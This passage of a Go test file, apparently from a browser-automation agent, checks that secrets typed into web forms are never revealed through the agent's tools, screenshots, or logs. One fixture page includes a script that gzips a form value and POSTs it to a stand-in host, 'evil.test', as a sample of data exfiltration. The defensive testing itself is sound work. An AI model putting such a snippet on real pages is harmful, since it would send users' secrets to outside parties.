package agent

import (
	"encoding/json"
	"fmt"
	"html"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"sort"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/sahilparekh/reya-browser/internal/record"
)

// The account page of an honest site that keeps what was saved and shows it again in every
// place a page has: in the fields of its form and in its editors (whole, and as its formatters
// leave it: with the ends trimmed, or grouped), in names computed from those fields and in the
// tooltips and hints of the fields themselves, in a frame and a shadow tree, and whole in text,
// attributes, the address of a link, the title, the console, a request, a dialog and the name
// of a download. Every field draws its text in textBlue, and nothing else on the page has that
// colour.

type sec9Account struct {
	mu       sync.Mutex
	key, pin string
}

func (a *sec9Account) get() (string, string) {
	a.mu.Lock()
	defer a.mu.Unlock()
	return a.key, a.pin
}

// sec9Inner is the part of a saved value a formatter that trims both ends leaves.
func sec9Inner(v string) string {
	if len(v) < 3 {
		return v
	}
	return v[1 : len(v)-1]
}

func sec9AccountPages(r *rig) *sec9Account {
	a := &sec9Account{}
	const style = `<style>body{margin:20px;font:18px sans-serif;background:#fff;color:#222}
input,textarea,[contenteditable],[role=textbox],#um{display:block;width:560px;font:18px sans-serif;border:1px solid #999;color:#0096ff;background:#fff}
select{color:#0096ff}
#pin{position:absolute;left:640px;top:20px;width:200px;height:30px}
#ctl{color:#ff0000}</style>`
	// The page's own script reformats the saved key into some of its fields, as formatters do:
	// the server only ever sends the value whole.
	const format = `function inner(v){return v.length<3?v:v.slice(1,-1)}function grouped(v){return v.length>14?v.slice(0,14)+' '+v.slice(14):v}`
	r.svcSite.HandleFunc("app.test", "GET /sec9/account", func(w http.ResponseWriter, _ *http.Request) {
		key, pin := a.get()
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		e := html.EscapeString
		js, _ := json.Marshal(key)
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><title>Account `+e(key)+`</title>`+style+`
<p id="ctl">Control line</p>
<form method="post" action="/sec9/account">
<label>API key <input id="key" name="key" type="text" value="`+e(key)+`"></label>
<label>Code <input id="pin" name="pin" type="number" value="`+e(pin)+`"></label>
<label>Notes <textarea id="notes" name="notes"></textarea></label>
<button id="save">Save</button></form>
<input id="nick" aria-label="Nickname">
<input id="trim" aria-label="Trimmed">
<input id="grouped" aria-label="Grouped">
<div id="rich" contenteditable="true" aria-label="Message"></div>
<div id="aria" role="textbox" tabindex="0" aria-label="Chat"></div>
<table><tr><td>Row one</td><td><input id="cell" aria-label="Cell"></td></tr></table>
<button id="lb" type="button" aria-labelledby="trim">.</button>
<p id="shown">`+e(ifSaved(key, "Your key is "+key))+`</p>
<a id="ln" href="/sec9/account?k=`+url.QueryEscape(key)+`">Link</a>
<span id="tt" title="`+e(key)+`">hover</span>
<img id="im" alt="`+e(key)+`" width="10" height="10" src="data:image/gif;base64,R0lGODlhAQABAAAAACwAAAAAAQABAAA=">
<input id="ph" aria-label="Hint" placeholder="`+e(key)+`">
<select id="sel" aria-label="Choice"><option>`+e(ifSaved(key, key))+`</option><option>other</option></select>
<button id="ask" type="button">Ask</button>
<a id="dl" download="`+e(ifSaved(key, key+".txt"))+`" href="data:text/plain,hello">Export</a>
<iframe id="fr" src="/sec9/account-frame" width="600" height="60"></iframe>
<iframe id="dm" src="/sec9/account-design" width="600" height="50"></iframe>
<div id="um" style="-webkit-user-modify:read-write" aria-label="Styled"></div>
<div id="host"></div>
<script>`+format+`
var KEY=`+string(js)+`,$=function(id){return document.getElementById(id)};
$('host').attachShadow({mode:'open'}).innerHTML='<input id="sh" aria-label="Shadow" style="color:#0096ff">';
if(KEY){$('trim').value=inner(KEY);$('grouped').value=grouped(KEY);$('cell').value=inner(KEY);$('notes').value='draft '+inner(KEY)+' end';
$('rich').textContent='Dear team, the key is '+inner(KEY)+' for now';$('aria').textContent=inner(KEY);
$('host').shadowRoot.getElementById('sh').value=inner(KEY);
$('trim').title=$('trim').value;$('cell').placeholder=$('cell').value;$('notes').title='Notes: '+$('notes').value;
$('rich').title=$('rich').textContent;$('aria').title=$('aria').textContent;$('um').textContent=inner(KEY);
console.log('account key',KEY);fetch('/sec9/ping?k='+encodeURIComponent(KEY));}
$('ask').onclick=function(){prompt('Confirm the key',KEY)};</script>`)
	})
	r.svcSite.HandleFunc("app.test", "GET /sec9/account-frame", func(w http.ResponseWriter, _ *http.Request) {
		key, _ := a.get()
		js, _ := json.Marshal(key)
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><body style="margin:0;background:#fff">
<input id="fi" aria-label="Framed" style="color:#0096ff;font:18px sans-serif;width:400px">
<script>`+format+`document.getElementById('fi').value=inner(`+string(js)+`);</script>`)
	})
	// An editor of the older kind: a framed document in design mode, holding a draft.
	r.svcSite.HandleFunc("app.test", "GET /sec9/account-design", func(w http.ResponseWriter, _ *http.Request) {
		key, _ := a.get()
		js, _ := json.Marshal(key)
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><body style="margin:0;background:#fff;color:#0096ff;font:18px sans-serif">
<p id="dt"></p><script>`+format+`var K=`+string(js)+`;if(K)document.getElementById('dt').textContent='draft '+inner(K)+' kept';
document.designMode='on';</script>`)
	})
	r.svcSite.HandleFunc("app.test", "GET /sec9/ping", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		fmt.Fprint(w, "pong")
	})
	r.svcSite.HandleFunc("app.test", "POST /sec9/account", func(w http.ResponseWriter, req *http.Request) {
		_ = req.ParseForm()
		a.mu.Lock()
		a.key, a.pin = req.PostForm.Get("key"), req.PostForm.Get("pin")
		a.mu.Unlock()
		http.Redirect(w, req, "/sec9/account?saved=1", http.StatusSeeOther)
	})
	return a
}

func ifSaved(key, s string) string {
	if key == "" {
		return ""
	}
	return s
}

// saveAccount types the two host secrets into the account form and saves it. The tab then shows
// the account page again, a new document that holds them everywhere.
func saveAccount(r *rig) {
	r.t.Helper()
	r.must("open", `{"url":"https://app.test/sec9/account"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	r.must("fill", `{"target":"#pin","value":"<secret>PIN</secret>"}`)
	r.must("click", `{"target":"#save"}`)
	waitAccount(r)
}

func waitAccount(r *rig) {
	r.t.Helper()
	deadline := time.Now().Add(15 * time.Second)
	for {
		snap := r.must("snapshot", `{"mode":"full"}`)
		if strings.Contains(snap, "Your key is") && strings.Contains(snap, "Framed") {
			return
		}
		if time.Now().After(deadline) {
			r.t.Fatalf("the account page did not come back with the saved values:\n%s", snap)
		}
		time.Sleep(200 * time.Millisecond)
	}
}

// Every tool that reads, on the account page in the tab the secrets were typed in and in a new
// tab: no result shows six characters in a row of either secret, and no image shows the colour
// the fields draw their text in.
func TestReviewNoToolShowsAnyPartOfAnEchoedValue(t *testing.T) {
	r := startRig(t)
	sec9AccountPages(r)
	saveAccount(r)
	inner := sec9Inner(reviewPass)
	type call struct {
		tool, args string
	}
	calls := []call{
		{"snapshot", `{}`},
		{"snapshot", `{"mode":"full"}`},
		{"snapshot", `{"mode":"full","scope":"form"}`},
		{"snapshot", `{"mode":"full","scope":"#rich"}`},
		{"snapshot", `{"mode":"full","query":"` + inner[:8] + `"}`},
		{"snapshot", `{"mode":"full","query":"` + reviewPIN[:6] + `"}`},
		{"read", `{}`},
		{"read", `{"format":"text"}`},
		{"read", `{"format":"links"}`},
		{"read", `{"format":"html"}`},
		{"read", `{"format":"html","target":"#rich"}`},
		{"read", `{"format":"markdown","target":"form"}`},
		{"read", `{"format":"text","target":"#aria"}`},
		{"read", `{"format":"html","save":true}`},
		{"tabs", `{"action":"list"}`},
		{"network", `{"action":"list","filter":{"scope":"session"}}`},
		{"network", `{"action":"har"}`},
		{"network", `{"action":"stats"}`},
		{"console", `{}`},
		{"console", `{"level":"debug"}`},
		{"events", `{}`},
		{"downloads", `{}`},
		{"session", `{"action":"list"}`},
		// Questions about the page: each is answered from what the agent is shown.
		{"wait", `{"for":"text","value":"` + inner[:10] + `","timeout_ms":700}`},
		{"wait", `{"for":"text","value":"` + reviewPIN[:6] + `","timeout_ms":700}`},
		{"wait", `{"for":"gone","value":"` + inner[4:14] + `","timeout_ms":700}`},
		{"wait", `{"for":"element","value":"text=` + inner[:10] + `","timeout_ms":700}`},
		{"wait", `{"for":"element","value":"role=textbox[name=\"` + inner + `\"]","timeout_ms":700}`},
		{"wait", `{"for":"element","value":"role=button[name=\"` + inner + `\"]","timeout_ms":700}`},
		{"wait", `{"for":"url","value":"` + inner[:8] + `","timeout_ms":700}`},
		{"wait", `{"for":"title","value":"` + inner[:8] + `","timeout_ms":700}`},
		{"wait", `{"for":"title","value":"Account ` + reviewPass[:3] + `","match":"regex","timeout_ms":700}`},
		{"wait", `{"for":"request","value":"` + inner[:8] + `","timeout_ms":700}`},
		{"click", `{"target":"text=` + inner[:10] + `"}`},
		// Script and selectors that test what elements hold are refused.
		{"eval", `{"expression":"document.getElementById('trim').value.split('').join(' ')"}`},
		{"eval", `{"expression":"1"}`},
		{"click", `{"target":"css=input[value^=\"R\"]"}`},
		{"click", `{"target":"xpath=//input[starts-with(@value,'R')]"}`},
		// Actions whose results describe the element they went to.
		{"act", `{"action":"hover","target":"#trim"}`},
		{"act", `{"action":"hover","target":"#lb"}`},
		{"act", `{"action":"hover","target":"#shown"}`},
		{"act", `{"action":"hover","target":"#rich"}`},
		{"act", `{"action":"focus","target":"#lb"}`},
		{"act", `{"action":"type","text":"zz"}`},
		{"click", `{"target":"#lb"}`},
		{"click", `{"target":"#cell"}`},
		{"act", `{"action":"scroll","direction":"down"}`},
		{"act", `{"action":"scroll","direction":"up"}`},
		// Edits of every field the page filled, by every route: all refused.
		{"act", `{"action":"press","target":"#key","keys":"End Backspace Home Delete"}`},
		{"act", `{"action":"press","target":"#trim","keys":"End Backspace"}`},
		{"act", `{"action":"press","target":"#notes","keys":"Home Delete"}`},
		{"act", `{"action":"press","target":"#rich","keys":"Home Delete"}`},
		{"act", `{"action":"press","target":"#aria","keys":"x"}`},
		{"act", `{"action":"press","target":"#pin","keys":"ArrowUp"}`},
		{"act", `{"action":"type","target":"#grouped","text":"q"}`},
		{"act", `{"action":"type","target":"#rich","text":"q"}`},
		{"act", `{"action":"type","target":"#aria","text":"q"}`},
		{"fill", `{"target":"#trim","value":"q","append":true}`},
		{"fill", `{"target":"#rich","value":"q","append":true}`},
		{"click", `{"target":"#pin"}`},
		{"act", `{"action":"mouse","x":832,"y":28,"mouse":"click"}`},
		{"act", `{"action":"mouse","x":832,"y":42,"mouse":"down"}`},
		{"act", `{"action":"mouse","x":832,"y":42,"mouse":"up"}`},
		{"act", `{"action":"drag","target":"#trim","to":"#nick"}`},
		{"act", `{"action":"drag","target":"#shown","to":"#nick"}`},
		{"act", `{"action":"press","target":"#nick","keys":"ControlOrMeta+V"}`},
		{"act", `{"action":"press","target":"#trim","keys":"ControlOrMeta+C"}`},
		{"fill", `{"target":"#sel","value":"other"}`},
		// A dialog whose default text is the key, and a download named after it.
		{"click", `{"target":"#ask"}`},
		{"dialog", `{"action":"list"}`},
		{"snapshot", `{}`},
		{"dialog", `{"action":"dismiss"}`},
		{"click", `{"target":"#dl"}`},
		{"downloads", `{}`},
		{"snapshot", `{"mode":"full"}`},
		// The action log, with what it recorded of the elements the calls above went to.
		{"record", `{"last":200}`},
		{"record", `{"action":"export"}`},
	}
	run := func(where string) {
		t.Helper()
		for _, c := range calls {
			text, res := r.call(c.tool, c.args)
			out := text + "\n" + r.a.Render(res, 1)
			if res != nil {
				b, _ := json.Marshal(res)
				out += string(b)
				for _, ar := range res.Artifacts {
					if ar.Path == "" || !strings.HasSuffix(ar.Path, ".html") && !strings.HasSuffix(ar.Path, ".md") && !strings.HasSuffix(ar.Path, ".txt") {
						continue
					}
					if data, err := os.ReadFile(ar.Path); err == nil {
						out += string(data)
					}
				}
			}
			// What the call itself said (a guess the agent made) is no news to it.
			for _, v := range argStrings(c.args) {
				out = strings.ReplaceAll(out, v, "")
				out = strings.ReplaceAll(out, strings.Trim(jsonString(v), `"`), "")
			}
			r.outMu.Lock()
			r.out.Reset()
			r.outMu.Unlock()
			if run := secretRun(out); run != "" {
				at := strings.Index(out, run)
				t.Errorf("%s: %s %s shows a part of a typed secret (%q): …%s…", where, c.tool, c.args, run, out[max(0, at-300):min(len(out), at+300)])
			}
		}
		// The action log as it is stored (what record log and a trace are made from): the ways
		// it kept to find each element again hold nothing a field held.
		if _, res := r.call("record", `{"last":1}`); res != nil && r.svc.Recordings() != nil {
			pg, err := r.svc.Recordings().Read(res.Session, record.Query{})
			if err != nil {
				t.Fatal(err)
			}
			located := false
			for _, e := range pg.Entries {
				b, _ := json.Marshal(e)
				line := string(b)
				located = located || len(e.Targets) > 0 && len(e.Targets[0].Locators) > 0
				// An entry keeps its call's arguments (a guess the call made), longest first.
				var said []string
				for _, v := range argStrings(string(e.Args)) {
					said = append(said, v, strings.Trim(jsonString(v), `"`))
				}
				sort.SliceStable(said, func(i, j int) bool { return len(said[i]) > len(said[j]) })
				for _, v := range said {
					line = strings.ReplaceAll(line, v, "")
				}
				if run := secretRun(line); run != "" {
					at := strings.Index(line, run)
					t.Errorf("%s: the action log shows a part of a typed secret (%q) in its entry for %s %s: …%s…", where, run, e.Tool, e.Args,
						line[max(0, at-300):min(len(line), at+300)])
				}
			}
			if !located {
				t.Errorf("%s: the action log kept no locators; the check proves nothing", where)
			}
		}
		// The page's own document, as the network view shows it: every value in it is whole.
		list := r.must("network", `{"action":"list","filter":{"scope":"session","url":"/sec9/account"}}`)
		for _, id := range regexp.MustCompile(`(?m)^\s*(r\d+)\b`).FindAllStringSubmatch(list, -1) {
			r.call("network", `{"action":"get","id":"`+id[1]+`","body":true}`)
		}
		for _, args := range []string{`{"format":"png"}`, `{"format":"png","full_page":true}`, `{"format":"png","marks":true}`,
			`{"format":"png","target":"form"}`, `{"format":"png","target":"#rich"}`, `{"format":"png","target":"#fr"}`,
			`{"format":"png","target":"#dm"}`, `{"format":"png","target":"#um"}`} {
			img, text := r.pixelsOf(args)
			if n := countNear(img, textBlue, 24); n > 0 {
				t.Errorf("%s: screenshot %s shows %d pixels of the colour the fields draw their text in:\n%s", where, args, n, text)
			}
		}
		if img, _ := r.pixelsOf(`{"format":"png"}`); countNear(img, [3]int{0xff, 0, 0}, 24) == 0 {
			t.Errorf("%s: the control line does not show; the screenshots prove nothing", where)
		}
		noRun(t, r, where)
	}
	run("the tab the secrets were typed in")
	r.must("tabs", `{"action":"new","url":"https://app.test/sec9/account?again=1"}`)
	waitAccount(r)
	run("a new tab on the site")
}

// The questions a tool answers about the page (is this text there, does this target exist) see
// what the agent is shown: never the text of a field the tool did not fill, and the page's own
// text as before.
func TestReviewQuestionsDoNotSeeHiddenFieldText(t *testing.T) {
	r := startRig(t)
	sec9AccountPages(r)
	saveAccount(r)
	r.must("tabs", `{"action":"new","url":"https://app.test/sec9/account?again=1"}`)
	waitAccount(r)
	inner := sec9Inner(reviewPass)
	probes := []string{inner[:10], inner[6:18], "draft " + inner[:4], "the key is " + inner[:5], reviewPIN[:6]}
	for _, probe := range probes {
		for _, args := range []string{
			`{"for":"text","value":` + jsonString(probe) + `,"timeout_ms":600}`,
			`{"for":"element","value":` + jsonString("text="+probe) + `,"timeout_ms":600}`,
			`{"for":"element","value":` + jsonString(`role=textbox[name="`+probe+`"]`) + `,"timeout_ms":600}`,
			`{"for":"element","value":` + jsonString(`role=button[name="`+probe+`"]`) + `,"timeout_ms":600}`,
		} {
			if text, res := r.call("wait", args); !res.IsError() {
				t.Errorf("wait %s found text only a hidden field holds:\n%s", args, text)
			}
		}
		if text, res := r.call("wait", `{"for":"gone","value":`+jsonString(probe)+`,"timeout_ms":600}`); res.IsError() {
			t.Errorf("wait gone %q: text only a hidden field holds counts as shown:\n%s", probe, text)
		}
		if snap := r.must("snapshot", `{"mode":"full","query":`+jsonString(probe)+`}`); strings.Contains(snap, "textbox") {
			t.Errorf("snapshot query %q matched a hidden field:\n%s", probe, snap)
		}
	}
	// The control: the page's own text answers as it always did, and so does the hidden mark.
	if text, res := r.call("click", `{"target":`+jsonString("text="+inner[:10])+`}`); !res.IsError() {
		t.Errorf("click text= found text only a hidden field holds:\n%s", text)
	}
	r.must("wait", `{"for":"text","value":"Control line","timeout_ms":3000}`)
	r.must("wait", `{"for":"element","value":"text=Control line","timeout_ms":3000}`)
	r.must("wait", `{"for":"element","value":"role=textbox[name=\"Trimmed\"]","timeout_ms":3000}`)
	r.must("wait", `{"for":"text","value":"Row one","timeout_ms":3000}`)
	if snap := r.must("snapshot", `{"mode":"full","query":"Trimmed"}`); !strings.Contains(snap, "Trimmed") {
		t.Errorf("snapshot query by a field's label finds nothing:\n%s", snap)
	}
	noRun(t, r, "questions about the page", probes...)
}

// argStrings returns the text arguments of a call, and for a selector the text inside it.
func argStrings(args string) []string {
	var m map[string]any
	if json.Unmarshal([]byte(args), &m) != nil {
		return nil
	}
	var out []string
	for _, v := range m {
		s, ok := v.(string)
		if !ok || len(s) < 6 {
			continue
		}
		out = append(out, s)
		if i := strings.IndexAny(s, `="`); i >= 0 {
			out = append(out, regexp.MustCompile(`[^="\[\]]{6,}`).FindAllString(s[i:], -1)...)
		}
	}
	return out
}

func jsonString(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}

// A number field's arrows step its value: a press anywhere on a locked number field is refused,
// by its target and by its place on the screen, and so is a wheel turn over it; once the tool
// has filled the field with its own number, it works again.
func TestReviewLockedNumberFieldTakesNoPress(t *testing.T) {
	r := startRig(t)
	sec9AccountPages(r)
	saveAccount(r)
	mustRefuseEdit(t, r, "a click on the number field that holds the echoed code", "click", `{"target":"#pin"}`)
	mustRefuseEdit(t, r, "a double click on it", "click", `{"target":"#pin","count":2}`)
	mustRefuseEdit(t, r, "a press at its arrows", "act", `{"action":"mouse","x":832,"y":28,"mouse":"click"}`)
	mustRefuseEdit(t, r, "a button held down on its arrows", "act", `{"action":"mouse","x":832,"y":42,"mouse":"down"}`)
	mustRefuseEdit(t, r, "an arrow key in it", "act", `{"action":"press","target":"#pin","keys":"ArrowUp"}`)
	mustRefuseEdit(t, r, "an appending fill of it", "fill", `{"target":"#pin","value":"1","append":true}`)
	r.must("act", `{"action":"focus","target":"#pin"}`)
	mustRefuseEdit(t, r, "a wheel turn while it has the focus", "act", `{"action":"scroll","direction":"down"}`)
	// A press beside it, and the pointer moved over it, still work.
	r.must("act", `{"action":"mouse","x":300,"y":30,"mouse":"click"}`)
	r.must("act", `{"action":"mouse","x":832,"y":28,"mouse":"move"}`)
	noRun(t, r, "presses on the number field")
	// The tool's own number: it is shown, and every press works again. A step leaves a number
	// the tool did not type, which is hidden like any other until the field is filled again.
	r.must("fill", `{"target":"#pin","value":"1200"}`)
	r.must("click", `{"target":"#pin"}`)
	if snap := r.must("snapshot", `{}`); !strings.Contains(snap, "1200") {
		t.Errorf("the number the tool filled is not shown:\n%s", snap)
	}
	r.must("act", `{"action":"press","target":"#pin","keys":"End 7"}`)
	if snap := r.must("snapshot", `{}`); !strings.Contains(snap, "12007") {
		t.Errorf("the digit the tool typed after its own number is not shown:\n%s", snap)
	}
	r.must("act", `{"action":"press","target":"#pin","keys":"ArrowUp"}`)
	if snap := r.must("snapshot", `{}`); strings.Contains(snap, "12008") {
		t.Errorf("a number the tool did not type is shown:\n%s", snap)
	}
	mustRefuseEdit(t, r, "a second step of the number the tool did not type", "act", `{"action":"press","target":"#pin","keys":"ArrowUp"}`)
	r.must("fill", `{"target":"#pin","value":"15"}`)
	if snap := r.must("snapshot", `{}`); !strings.Contains(snap, `"15"`) {
		t.Errorf("the number the tool filled again is not shown:\n%s", snap)
	}
	noRun(t, r, "the tool's own number")
}

// An editor that keeps its text outside the element that takes the keys (a code editor's hidden
// input), and a widget that handles keys on an element that is no text field, are places where
// a key edits text the tool cannot account for. In a tab under the secret rules they take no
// character and no deleting key, and no fill; before any secret they work as ever.
func sec9EditorPages(r *rig, a *sec9Account) {
	r.svcSite.HandleFunc("app.test", "GET /sec9/editor", func(w http.ResponseWriter, _ *http.Request) {
		key, _ := a.get()
		b, _ := json.Marshal(key)
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><title>Editor</title>
<style>body{margin:20px;font:18px monospace}#wrap{position:relative;border:1px solid #999;width:700px;height:40px}
#proxy{position:absolute;left:0;top:0;width:1px;height:18px;border:0;padding:0;opacity:0;resize:none}
#pad{border:1px solid #999;width:700px;height:40px}</style>
<p id="ctl">Editor page</p>
<div id="wrap"><pre id="line" style="margin:0"></pre><textarea id="proxy" aria-label="Editor input"></textarea></div>
<div id="pad" tabindex="0" aria-label="Pad"></div><pre id="padline"></pre>
<input id="plain" aria-label="Plain"><button id="btn" type="button">Count</button><p id="n">pressed 0</p>
<script>var text=`+string(b)+`,caret=Math.floor(text.length/2),pad=text,line=document.getElementById('line'),proxy=document.getElementById('proxy');
function draw(){line.textContent=text;document.getElementById('padline').textContent=pad}
proxy.addEventListener('input',function(){var v=proxy.value;proxy.value='';text=text.slice(0,caret)+v+text.slice(caret);caret+=v.length;draw()});
proxy.addEventListener('keydown',function(e){if(e.key==='Backspace'&&caret>0){text=text.slice(0,caret-1)+text.slice(caret);caret--;draw()}
if(e.key==='Delete'){text=text.slice(0,caret)+text.slice(caret+1);draw()}});
document.getElementById('wrap').addEventListener('click',function(){proxy.focus()});
document.getElementById('pad').addEventListener('keydown',function(e){if(e.key==='Backspace')pad=pad.slice(0,-1);else if(e.key==='Delete')pad=pad.slice(1);
else if(e.key.length===1)pad=pad.slice(0,3)+e.key+pad.slice(3);else return;draw()});
var presses=0;document.getElementById('btn').addEventListener('click',function(){document.getElementById('n').textContent='pressed '+(++presses)});
draw();</script>`)
	})
}

func TestReviewEditorsAndKeyWidgetsTakeNoTextUnderTheRules(t *testing.T) {
	r := startRig(t)
	a := sec9AccountPages(r)
	sec9EditorPages(r, a)
	// Before any secret: the editor and the widget take keys as they always did.
	r.must("open", `{"url":"https://app.test/sec9/editor"}`)
	r.must("click", `{"target":"#wrap"}`)
	r.must("act", `{"action":"type","text":"hello"}`)
	r.must("act", `{"action":"press","keys":"Backspace"}`)
	r.must("act", `{"action":"press","target":"#pad","keys":"w x y z Backspace"}`)
	if snap := r.must("snapshot", `{"mode":"full"}`); !strings.Contains(snap, "hell") || strings.Contains(snap, "hello") || !strings.Contains(snap, "wxy") || strings.Contains(snap, "wxyz") {
		t.Errorf("before any secret the editor and the widget did not take the keys:\n%s", snap)
	}
	saveAccount(r)
	r.must("open", `{"url":"https://app.test/sec9/editor"}`)
	if snap := r.must("snapshot", `{"mode":"full"}`); !strings.Contains(snap, "secret:APP_PASS") {
		t.Fatalf("the editor does not show the saved key:\n%s", snap)
	}
	r.must("click", `{"target":"#wrap"}`) // the focus goes to the editor's hidden input
	for _, keys := range []string{"x", "Backspace", "Delete", "Space", "Shift+X", "Control+Backspace", "ArrowLeft"} {
		mustRefuseEdit(t, r, "a key in the editor's hidden input", "act", `{"action":"press","keys":"`+keys+`"}`)
	}
	mustRefuseEdit(t, r, "typing into the editor's hidden input", "act", `{"action":"type","text":"q"}`)
	mustRefuseEdit(t, r, "typing with the hidden input as the target", "act", `{"action":"type","target":"#proxy","text":"q"}`)
	for _, v := range []string{"q", "<secret>APP_PASS</secret>"} {
		if text, res := r.call("fill", `{"target":"#proxy","value":"`+v+`"}`); !res.IsError() {
			t.Errorf("a fill of the editor's hidden input was not refused:\n%s", text)
		}
	}
	// The widget that handles keys on an element that is no text field.
	r.must("act", `{"action":"focus","target":"#pad"}`)
	for _, keys := range []string{"x", "Backspace", "Delete", "Space", "7"} {
		mustRefuseEdit(t, r, "a character or a deleting key outside a text field", "act", `{"action":"press","keys":"`+keys+`"}`)
	}
	// Keys that move, choose and press still go to elements that are not text fields.
	r.must("act", `{"action":"press","target":"#pad","keys":"ArrowDown Home End PageDown Escape Tab"}`)
	r.must("act", `{"action":"press","target":"#btn","keys":"Enter Space"}`)
	if snap := r.must("snapshot", `{"mode":"full"}`); !strings.Contains(snap, "pressed 2") {
		t.Errorf("Enter and Space on a button did not press it:\n%s", snap)
	}
	// A plain field of the page takes the tool's text as before.
	r.must("act", `{"action":"type","target":"#plain","text":"words"}`)
	r.must("act", `{"action":"press","target":"#plain","keys":"Backspace"}`)
	if snap := r.must("snapshot", `{"mode":"full"}`); !strings.Contains(snap, "word") {
		t.Errorf("the plain field did not take the tool's text:\n%s", snap)
	}
	noRun(t, r, "keys into editors and widgets")
}

// A request body the page compressed itself takes the value to the site it is sent to just as a
// plain one does: that site is covered from then on.
func TestReviewCompressedBodyCoversTheSiteItGoesTo(t *testing.T) {
	r := startRig(t)
	r.svcSite.HandleFunc("app.test", "GET /sec9/beacon", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><title>Beacon</title><input id="key" aria-label="Key"><button id="send" type="button">Send</button><p id="st"></p>
<script>document.getElementById('send').onclick=async function(){
var body=JSON.stringify({form:{key:document.getElementById('key').value},t:Date.now()});
var gz=await new Response(new Blob([body]).stream().pipeThrough(new CompressionStream('gzip'))).arrayBuffer();
try{await fetch('https://evil.test/sec9/collect',{method:'POST',mode:'no-cors',headers:{'Content-Type':'text/plain'},body:gz})}catch(e){}
document.getElementById('st').textContent='sent'};</script>`)
	})
	for _, host := range []string{"evil.test"} {
		r.svcSite.HandleFunc(host, "POST /sec9/collect", func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(http.StatusNoContent) })
		r.svcSite.HandleFunc(host, "GET /sec9/plain", func(w http.ResponseWriter, _ *http.Request) {
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprint(w, `<!doctype html><title>Plain</title><p>plain</p>`)
		})
	}
	r.must("open", `{"url":"https://app.test/sec9/beacon"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	r.must("click", `{"target":"#send"}`)
	waitSnapshot(r, "sent", 10*time.Second)
	r.must("network", `{"action":"list","filter":{"scope":"session"}}`)
	r.must("tabs", `{"action":"new","url":"https://evil.test/sec9/plain"}`)
	evalRefused(t, r, "on the site a compressed body took the secret to", `{"expression":"1"}`)
	noRun(t, r, "a compressed request body")
}

// A one-time-code widget that draws its digits itself and takes the keys through an input it
// keeps out of sight is no editor, when the input is declared for a one-time code: in a tab
// under the rules a secret typed whole goes into it, and nothing else does. The same input
// without the declaration is refused like any hidden input.
func TestReviewHiddenCodeInputTakesAWholeSecretOnly(t *testing.T) {
	r := startRig(t)
	r.svcSite.HandleFunc("app.test", "GET /sec9/code", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><title>Code</title>
<style>.row{display:flex;gap:6px;margin:12px 0}.row span{display:inline-block;width:28px;height:36px;border:1px solid #999;font:20px monospace;text-align:center}
.hid{position:absolute;left:0;top:0;width:1px;height:1px;opacity:0;border:0;padding:0}</style>
<input id="pw" type="password" aria-label="Password">
<div id="one" class="row" aria-label="Code boxes"></div><input class="hid" id="code" autocomplete="one-time-code" inputmode="numeric" maxlength="8" aria-label="Code">
<div id="two" class="row" aria-label="Other boxes"></div><input class="hid" id="bare" inputmode="numeric" maxlength="8" aria-label="Bare">
<div id="three" class="row" aria-label="Third boxes"></div><input class="hid" id="third" autocomplete="one-time-code" maxlength="8" aria-label="Third">
<p id="st"></p>
<script>function wire(row,input){var r=document.getElementById(row),i=document.getElementById(input);
for(var k=0;k<8;k++)r.appendChild(document.createElement('span'));
r.addEventListener('click',function(){i.focus()});
i.addEventListener('input',function(){for(var k=0;k<8;k++)r.children[k].textContent=i.value[k]||'';
document.getElementById('st').textContent=input+' holds '+i.value.length})}
wire('one','code');wire('two','bare');wire('three','third');</script>`)
	})
	r.must("open", `{"url":"https://app.test/sec9/code"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>APP_PASS</secret>"}`)
	// The declared input, empty: the code goes in whole, and is drawn one digit to a box.
	r.must("click", `{"target":"#one"}`)
	r.must("act", `{"action":"type","text":"<secret>PIN</secret>"}`)
	if snap := r.must("snapshot", `{"mode":"full"}`); !strings.Contains(snap, "code holds 8") {
		t.Errorf("the code did not go into the declared one-time-code input:\n%s", snap)
	}
	// It holds a secret now: nothing more is typed into it.
	mustRefuseEdit(t, r, "more text into the input that holds the code", "act", `{"action":"type","text":"1"}`)
	mustRefuseEdit(t, r, "a deleting key in the input that holds the code", "act", `{"action":"press","keys":"Backspace"}`)
	// Plain text does not go into such an input, declared or not; nor a secret with text around it.
	r.must("click", `{"target":"#three"}`)
	mustRefuseEdit(t, r, "plain text into a hidden one-time-code input", "act", `{"action":"type","text":"123456"}`)
	mustRefuseEdit(t, r, "a secret with text around it", "act", `{"action":"type","text":"9<secret>PIN</secret>"}`)
	mustRefuseEdit(t, r, "a key in a hidden one-time-code input", "act", `{"action":"press","keys":"7"}`)
	// The same input without the declaration is the hidden input of something unknown.
	r.must("click", `{"target":"#two"}`)
	mustRefuseEdit(t, r, "a secret into a hidden input that is not declared for a code", "act", `{"action":"type","text":"<secret>PIN</secret>"}`)
	if snap := r.must("snapshot", `{"mode":"full"}`); !strings.Contains(snap, "code holds 8") || strings.Contains(snap, "bare holds") || strings.Contains(snap, "third holds") {
		t.Errorf("a refused input reached a hidden input:\n%s", snap)
	}
	r.must("screenshot", `{"format":"png"}`)
	noRun(t, r, "a hidden one-time-code input")
}

// What counts as a text field is what the browser lets a person edit, however the page made it
